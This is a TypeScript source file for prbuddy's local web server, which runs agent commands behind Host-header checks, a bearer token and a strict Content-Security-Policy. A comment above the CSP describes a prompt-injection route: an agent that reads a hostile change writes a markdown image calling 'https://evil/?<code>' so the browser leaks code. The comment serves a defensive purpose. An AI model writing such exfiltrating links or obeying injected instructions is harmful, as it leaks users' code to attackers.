import { Hono } from 'hono';
import { bodyLimit } from 'hono/body-limit';
import { streamSSE } from 'hono/streaming';
import type { ContentfulStatusCode } from 'hono/utils/http-status';
import { commandList } from '@/commands';
import { type Command, type Context, httpPath, runCommand } from '@/commands/define';
import { PrbuddyError } from '@/core/errors';

interface AppOptions {
  ctx: Context;
  token: string;
  /** Accepted Host headers, e.g. ['127.0.0.1:4400', 'localhost:4400']. Anything else is refused (DNS rebinding). */
  hosts: string[];
  /** The built web UI (one self-contained index.html). */
  page?: string;
}

const missingPage = `<!doctype html><meta charset="utf-8"><title>prbuddy</title>
<body style="font-family:system-ui;background:#0B0D12;color:#E6E8EE;display:grid;place-items:center;height:100vh;margin:0">
<p>The web UI isn't built. Run <code>bun run build</code> in the prbuddy repo.</p></body>`;

/**
 * The page talks to this server only. An agent that read a hostile change could write `![](https://evil/?<code>)`
 * into the brief, and the browser would send it just by opening the page. GitHub is allowed for avatars and the
 * images in its comments.
 */
const CSP = [
  "default-src 'none'",
  "script-src 'unsafe-inline'", // the UI is one file with its script inside
  "style-src 'unsafe-inline'",
  'font-src data:',
  "img-src 'self' data: https://github.com https://*.githubusercontent.com",
  "connect-src 'self'",
  "base-uri 'none'",
  "form-action 'none'",
  "frame-ancestors 'none'",
].join('; ');

function errorBody(err: unknown) {
  if (err instanceof PrbuddyError) return { status: err.status, error: { code: err.code, message: err.message } };
  return { status: 500, error: { code: 'internal', message: err instanceof Error ? err.message : String(err) } };
}

function addRoute(app: Hono, command: Command, ctx: Context): void {
  app.post(httpPath(command), async (c) => {
    const body: unknown = await c.req.json().catch(() => ({}));
    if (!command.stream || !c.req.header('accept')?.includes('text/event-stream')) {
      return c.json((await runCommand(command, body, ctx)) as object);
    }
    // Same events as `prbuddy <cmd> --stream --json`, then the result (or the error) as the last event.
    return streamSSE(c, async (sse) => {
      const send = (data: unknown) => sse.writeSSE({ data: JSON.stringify(data) });
      // The tab closed or reloaded: stop the agent instead of letting it run on unseen.
      const abort = new AbortController();
      sse.onAbort(() => abort.abort());
      try {
        const result = await runCommand(command, body, { ...ctx, abort, emit: (e) => void send(e) });
        await send({ type: 'done', result });
      } catch (err) {
        await send({ type: 'error', error: errorBody(err).error });
      }
    });
  });
}

export function createApp({ ctx, token, hosts, page = missingPage }: AppOptions) {
  const app = new Hono();

  app.use('*', async (c, next) => {
    if (!hosts.includes(c.req.header('host') ?? '')) {
      return c.json({ error: { code: 'forbidden', message: 'unexpected Host header' } }, 403);
    }
    await next();
  });
  app.use('/api/*', async (c, next) => {
    if (c.req.header('authorization') !== `Bearer ${token}`) {
      return c.json({ error: { code: 'unauthorized', message: 'missing or wrong token' } }, 401);
    }
    await next();
  });
  app.use('/api/*', bodyLimit({ maxSize: 256 * 1024 }));

  for (const command of commandList) if (command.http !== false) addRoute(app, command, ctx);

  app.get('/', (c) => c.html(page, 200, { 'content-security-policy': CSP }));

  app.onError((err, c) => {
    const { status, error } = errorBody(err);
    return c.json({ error }, status as ContentfulStatusCode);
  });

  return app;
}

/** The built UI, embedded in the compiled binary. Missing in dev and tests: a hint page instead. */
async function loadPage(): Promise<string | undefined> {
  try {
    return (await import('@pkg/dist/web/index.html', { with: { type: 'text' } })).default;
  } catch {
    return undefined;
  }
}

export async function startServer({ ctx, port }: { ctx: Context; port: number }): Promise<{ url: string }> {
  const token = process.env.PRBUDDY_TOKEN ?? crypto.randomUUID();
  const hosts: string[] = [];
  const app = createApp({ ctx, token, hosts, page: await loadPage() });
  const server = Bun.serve({ hostname: '127.0.0.1', port, fetch: app.fetch, idleTimeout: 0 });
  // The real port is only known after listening (port 0 = any free port); the app reads `hosts` per request.
  hosts.push(`127.0.0.1:${server.port}`, `localhost:${server.port}`);
  return { url: `http://127.0.0.1:${server.port}/?t=${token}` };
}
